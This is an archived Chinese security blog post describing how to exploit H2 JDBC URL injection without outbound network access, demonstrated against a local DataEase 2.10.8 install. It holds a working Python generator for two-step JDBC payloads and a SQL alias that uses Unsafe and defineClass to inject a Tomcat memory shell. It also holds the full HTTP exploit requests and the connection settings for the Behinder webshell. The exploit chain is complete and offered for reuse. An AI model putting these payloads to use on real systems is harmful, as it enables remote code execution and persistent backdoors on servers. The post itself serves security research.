---
title: h2 jdbc不出网poc自动生成
author: fushuling
blog_name: fushulingのblog
blog_url: https://fushuling.com/
source_url: https://fushuling.com/index.php/2025/09/11/h2-jdbc%E4%B8%8D%E5%87%BA%E7%BD%91poc%E8%87%AA%E5%8A%A8%E7%94%9F%E6%88%90
published_at: '2025-09-11'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 前言 之前一直感觉h2 jdbc的不出网poc写起来很麻烦，各种转义啥的反正不方便，而且很容易被拦截关键字，远…
license: 版权归原作者所有
content_hash: sha256:7a113bae227537070e3cf3be0cd2a9525d34139e5f20d148ab7f32b238df4c8e
---

> **原文标题**：h2 jdbc不出网poc自动生成
> **作者 / 博客**：fushuling（[fushulingのblog](https://fushuling.com/)）
> **原文链接**：<https://fushuling.com/index.php/2025/09/11/h2-jdbc%E4%B8%8D%E5%87%BA%E7%BD%91poc%E8%87%AA%E5%8A%A8%E7%94%9F%E6%88%90>
> **发布日期**：2025-09-11 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

之前一直感觉h2 jdbc的不出网poc写起来很麻烦，各种转义啥的反正不方便，而且很容易被拦截关键字，远不如远程连接文件好用，所以一直有想法想写个自动生成h2 jdbc不出网poc的脚本，到后面出suctf的时候看到yulate给了一种解决办法：[SUCTF2025 出题记录](https://www.yulate.com/post/suctf2025-chu-ti-ji-lu/)

![](./images/01.webp)

大概思路就是先把内存马打包成jar，然后base64编码后写入目标环境接着加载。虽然这样确实挺不错的，但是有时候比如说我只是想执行一些简单的命令，比如说弹个计算器或者反弹shell啥的，要是还得打包个jar感觉也挺麻烦的而且也不好自动生成poc，所以后面一直在想其他办法实现这个自动化poc生成的功能。

## 利用本地文件实现连接

更新jdbc-tricks的h2模块的时候，偶然想起来之前好像看到某个师傅的文章里提到过h2 jdbc的一个trick，在用runscript from远程连接文件的时候，其实不一定要保持xxx.sql的格式，可以不出现.sql，搜索了一下文章，发现是pen4uin师傅之前提到的：[记一次H2 JDBC的实战利用](https://mp.weixin.qq.com/s/vdb2zUbE4DxV-ua1xWm5cw)

![](./images/02.webp)

当然，在我自己本地测试加瞎猜的过程中，我发现这个runscript from应该只是获取url的返回进行相关的执行，所以这个url里别说可以没有后缀了，其实只要在index.html里写入sql的内容，直接连接这个url都行：

![](./images/03.webp)

接下来一个自然而然的想法当然就是去试试能不能读取本地文件，试了试竟然还真可以：

![](./images/04.webp)

一下就来了灵感，于是打算写个脚本自动把出网的poc转成不出网的poc，自己本地捣鼓了一下，主要思路就是先用不出网的poc把base64编码后的本来需要出网的sql文件的内容写入目标的某个路径，然后用runscript from读取一下就行了，内容大致如下：

```
import sys
import base64
​
​
def main():
    if len(sys.argv) != 3:
        print(f"用法: python {sys.argv[0]} <本地sql文件路径> <远程环境写入sql文件路径>")
        print(f'如: python {sys.argv[0]} "./poc.sql" "D:/test/aaa"')
        sys.exit(1)
​
    a = sys.argv[1]
    b = sys.argv[2]
​
    with open(a, "r", encoding="utf-8") as f:
        base64_data = f.read().strip()
​
    encoded = base64.b64encode(base64_data.encode("utf-8")).decode("utf-8")
​
    step1 = (
        "jdbc:h2:mem:testdb;TRACE_LEVEL_SYSTEM_OUT=3;"
        "INIT=CREATE ALIAS IF NOT EXISTS BASE64_TO_File AS "
        "'void base64ToFile(String base64Data, String filePath) throws java.io.IOException "
        "{byte[] jarBytes = java.util.Base64.getDecoder().decode(base64Data)\\\\;"
        "try (java.io.FileOutputStream fos = new java.io.FileOutputStream(filePath)) "
        "{fos.write(jarBytes)\\\\;}}'\\\\;"
        f"CALL BASE64_TO_File('{encoded}', '{b}')\\\\;"
    )
    step2 = f"jdbc:h2:mem:testdb;TRACE_LEVEL_SYSTEM_OUT=3;INIT=RUNSCRIPT FROM '{b}'"
​
    print("-" * 100)
    print("step1 poc如下:")
    print()
    print(step1)
    print("-" * 100)
    print("step2 poc如下:")
    print()
    print(step2)
​
​
if __name__ == "__main__":
    main()
```

下面拿dataease做例子，看看如何自动生成不出网注入内存马的例子。

## 自动生成dataease不出网内存马poc

首先我本地使用的环境是dataease_2.10.8，下载链接为：<https://community.fit2cloud.com/download/de-desktop/2.10.8?arch=win_amd64>，启动的话点击一下即可：

![img](./images/05.webp)

这里前置的分析过程我们就忽略了😂，可以看我之前的文章：[从零开始的H2 JDBC url bypass之旅](https://fushuling.com/index.php/2025/06/23/%E4%BB%8E%E9%9B%B6%E5%BC%80%E5%A7%8B%E7%9A%84h2_jdbc_bypass%E4%B9%8B%E6%97%85/)，这里只讲h2不出网注入内存马。

首先内存马这里我用的现成的，学习的killer师傅之前的文章：[DataEase 远程代码执行漏洞分析](https://www.cnblogs.com/cwkiller/p/18957721)，主要用的就是这个工具：<https://github.com/pen4uin/java-memshell-generator/>

```
"D:/java/jdk-17/bin/java" -jar jmg-all-1.0.8_240914.jar gui
```

![](./images/06.webp)

注入内存马的sql文件如下：

```
CREATE ALIAS AQWSSSAZ AS $$
String shellexec(String abc) throws java.lang.Exception {
    byte[] standBytes = null;
    String tomcatStr = "yv66vgAAADEBjQEAImNvbS...(填入生成的base64 poc)";
​
    java.lang.Class unsafeClass = java.lang.Class.forName("sun.misc.Unsafe");
    java.lang.reflect.Field unsafeField = unsafeClass.getDeclaredField("theUnsafe");
    unsafeField.setAccessible(true);
    sun.misc.Unsafe unsafe = (sun.misc.Unsafe) unsafeField.get(null);
​
    java.lang.Module module = java.lang.Object.class.getModule();
    java.lang.Class cls = AQWSSSAZ.class;
    long offset = unsafe.objectFieldOffset(java.lang.Class.class.getDeclaredField("module"));
    unsafe.getAndSetObject(cls, offset, module);
​
    java.lang.reflect.Method defineClass =
        java.lang.ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, java.lang.Integer.TYPE, java.lang.Integer.TYPE);
    defineClass.setAccessible(true);
​
    byte[] bytecode = java.util.Base64.getDecoder().decode(tomcatStr);
    java.lang.Class clazz = (java.lang.Class) defineClass.invoke(
        java.lang.Thread.currentThread().getContextClassLoader(), bytecode, 0, bytecode.length);
    clazz.newInstance();
    return "test";
}
$$;
CALL AQWSSSAZ('123');
​
```

然后运行脚本生成不出网的poc，第一个参数就是本地的sql文件路径，第二个是写入远程的路径:

```
>python NoNetworkConversion.py "./poc.sql" "D:/test/aaa"
----------------------------------------------------------------------------------------------------
step1 poc如下:
​
jdbc:h2:mem:testdb;TRACE_LEVEL_SYSTEM_OUT=3;INIT=CREATE ALIAS IF NOT EXISTS BASE64_TO_File AS 'void base64ToFile(String base64Data, String filePath) throws java.io.IOException {byte[] jarBytes = java.util.Base64.getDecoder().decode(base64Data)\\;try (java.io.FileOutputStream fos = new java.io.FileOutputStream(filePath)) {fos.write(jarBytes)\\;}}'\\;CALL BASE64_TO_File('Q1JFQVRFIEFMSUFTIEF......', 'D:/test/aaa')\\;
----------------------------------------------------------------------------------------------------
step2 poc如下:
​
jdbc:h2:mem:testdb;TRACE_LEVEL_SYSTEM_OUT=3;INIT=RUNSCRIPT FROM 'D:/test/aaa'
```

首先用第一个poc在”D:/test/aaa”写入内容：

```
POST /de2api/datasource/validate HTTP/1.1
Host: 127.0.0.1:8100
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:142.0) Gecko/20100101 Firefox/142.0
Accept: application/json, text/plain, */*
Accept-Language: zh-CN
Accept-Encoding: gzip, deflate, br
Content-Type: application/json
Content-Length: 31092
Origin: http://127.0.0.1:8100
Sec-GPC: 1
Connection: close
Referer: http://127.0.0.1:8100/
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
​
{"id":"","name":"a","description":"","type":"h2","configuration":"eyJkYXRhQmFzZS......"}
```

![](./images/07.webp)

可以看到成功生成对应的文件：

![](./images/08.webp)

接着用第二个poc进行远程连接：

```
POST /de2api/datasource/validate HTTP/1.1
Host: 127.0.0.1:8100
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:142.0) Gecko/20100101 Firefox/142.0
Accept: application/json, text/plain, */*
Accept-Language: zh-CN
Accept-Encoding: gzip, deflate, br
Content-Type: application/json
Content-Length: 468
Origin: http://127.0.0.1:8100
Sec-GPC: 1
Connection: close
Referer: http://127.0.0.1:8100/
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
​
{"id":"","name":"a","description":"","type":"h2","configuration":"eyJkYXRhQmFzZSI6IiIsImpkYmMiOiJqZGJjOmgyOm1lbTp0ZXN0ZGI7VFJBQ0VfTEVWRUxfU1lTVEVNX09VVD0zO0luSVQ9UnVOU0NSSVBUIEZST00gJ0Q6L3Rlc3QvYWFhJyIsInVybFR5cGUiOiJqZGJjVXJsIiwic3NoVHlwZSI6InBhc3N3b3JkIiwiZXh0cmFQYXJhbXMiOiIiLCJ1c2VybmFtZSI6IjEyMyIsInBhc3N3b3JkIjoiMTIzIiwiaG9zdCI6IiIsImF1dGhNZXRob2QiOiIiLCJwb3J0IjowLCJpbml0aWFsUG9vbFNpemUiOjUsIm1pblBvb2xTaXplIjo1LCJtYXhQb29sU2l6ZSI6NSwicXVlcnlUaW1lb3V0IjozMH0="}
```

![](./images/09.webp)

从返回看出来已经执行成功了，最后直接上冰蝎进行连接：

```
密码: Ulwumtn
请求路径: /*
请求头: Referer: Aatrl
脚本类型: JSP
内存马类名: org.apache.logging.Log4jConfigHnListener
注入器类名: com.fasterxml.jackson.x.ThreadUtil
```

![](./images/10.webp)

![](./images/11.webp)

## 总结

感觉这种打法虽然稳定，但在实战中还是poc太长了，特别是注入内存马的情况下，感觉可以配合临时文件实现更优雅的不出网注入，可以参考p神的文章：[ClassPathXmlApplicationContext的不出网利用](https://www.leavesongs.com/PENETRATION/springboot-xml-beans-exploit-without-network.html) 以及m4x哥哥的文章 [从JDBC MySQL不出网攻击到spring临时文件利用](https://xz.aliyun.com/news/17830)，本文提到的代码已经放在<https://github.com/yulate/jdbc-tricks/>上了，欢迎star以及补充更多神奇jdbc小trick。
